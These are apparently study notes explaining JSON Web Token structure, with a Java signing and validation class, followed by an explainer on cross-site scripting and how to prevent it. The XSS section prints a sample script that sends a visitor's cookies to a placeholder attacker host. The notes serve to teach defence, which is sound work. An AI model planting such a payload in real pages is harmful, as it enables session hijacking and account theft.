## **JWT Token**

I'll break down the structure of a JSON Web Token (JWT) comprehensively, explaining its components, structure, and how it works.

JWT Structure:
A JWT consists of three parts separated by dots (.) and Base64Url encoded:
```
header.payload.signature
```

1. Header
```json
{
  "alg": "HS256",  // Algorithm used for signing
  "typ": "JWT"     // Token type
}
```
- Specifies the type and signing algorithm
- Common algorithms: HS256 (HMAC SHA-256), RS256 (RSA SHA-256)
- Tells how the signature will be generated

2. Payload (Claims)
```json
{
  "sub": "1234567890",    // Subject (typically user ID)
  "name": "John Doe",     // User name
  "iat": 1516239022,      // Issued At timestamp
  "exp": 1516239622,      // Expiration time
  "role": "admin"         // User role
}
```
Types of Claims:
- Registered Claims (Standard):
  - `iss` (Issuer)
  - `sub` (Subject)
  - `aud` (Audience)
  - `exp` (Expiration Time)
  - `nbf` (Not Before)
  - `iat` (Issued At)
  - `jti` (JWT ID)

- Public Claims:
  - Custom claims like user roles, permissions
  - Should be unique to avoid conflicts

- Private Claims:
  - Specific to your application
  - Shared only between parties that agree on their meaning

3. Signature
```
HMACSHA256(
  base64UrlEncode(header) + "." +
  base64UrlEncode(payload),
  secret
)
```
- Ensures token hasn't been tampered with
- Created by encoding header and payload, then signing with a secret key

Complete Example in Java:
```java
public class JwtTokenProvider {
    @Value("${jwt.secret}")
    private String secretKey;

    // Generate JWT Token
    public String generateToken(UserDetails userDetails) {
        Map<String, Object> claims = new HashMap<>();
        claims.put("sub", userDetails.getUsername());
        claims.put("role", userDetails.getAuthorities());
        claims.put("iat", new Date());
        
        return Jwts.builder()
            .setClaims(claims)
            .setExpiration(new Date(System.currentTimeMillis() + 86400000)) // 24 hours
            .signWith(SignatureAlgorithm.HS256, secretKey)
            .compact();
    }

    // Validate JWT Token
    public boolean validateToken(String token) {
        try {
            Jwts.parser()
                .setSigningKey(secretKey)
                .parseClaimsJws(token);
            return true;
        } catch (Exception e) {
            return false;
        }
    }
}
```

Token Workflow:
1. User logs in
2. Server generates JWT with user details
3. Client stores token (usually in localStorage/cookies)
4. Client sends token with each request
5. Server validates token signature and claims

Security Considerations:
- Keep secret key secure
- Use short expiration times
- Implement token rotation
- Validate all claims server-side

Mental Model:
Think of a JWT like a secure, tamper-proof ID badge:
- Header = Badge type and security features
- Payload = Personal information
- Signature = Holographic seal preventing forgery

## **XSS, CORS**

Let me explain XSS (Cross-Site Scripting) with a more detailed, practical example to help you understand how it can be harmful even without explicitly clicking a link:

Imagine a vulnerable website like a social media platform or forum where users can post comments. Here's a concrete scenario:

1. Malicious Script Injection:
An attacker posts a comment that contains a malicious JavaScript script, like this:
```html
<script>
    // Secretly capture user's cookies
    document.location='http://hacker-site.com/steal?cookie='+document.cookie;
</script>
```

2. How It Works:
- When other users load the page with this comment, the script automatically runs in their browser
- Without any click needed, the script can:
  - Steal the user's session cookies
  - Capture sensitive information
  - Perform actions on behalf of the user
  - Redirect the user to a malicious website
  - Access user's personal data

Real-World Consequences:
- If the stolen cookie contains login credentials, the attacker could:
  - Log into the user's account
  - Send messages from the user's account
  - Access private information
  - Make unauthorized transactions

Example Scenarios:
- A forum where an XSS script steals login tokens
- A comment section that runs a script to send spam
- A vulnerable search page that executes malicious scripts when results are displayed

Prevention Methods:
1. Input Sanitization: Clean and validate all user inputs
2. Output Encoding: Convert special characters to safe representations
3. Use Content Security Policy (CSP)
4. Implement framework-level protections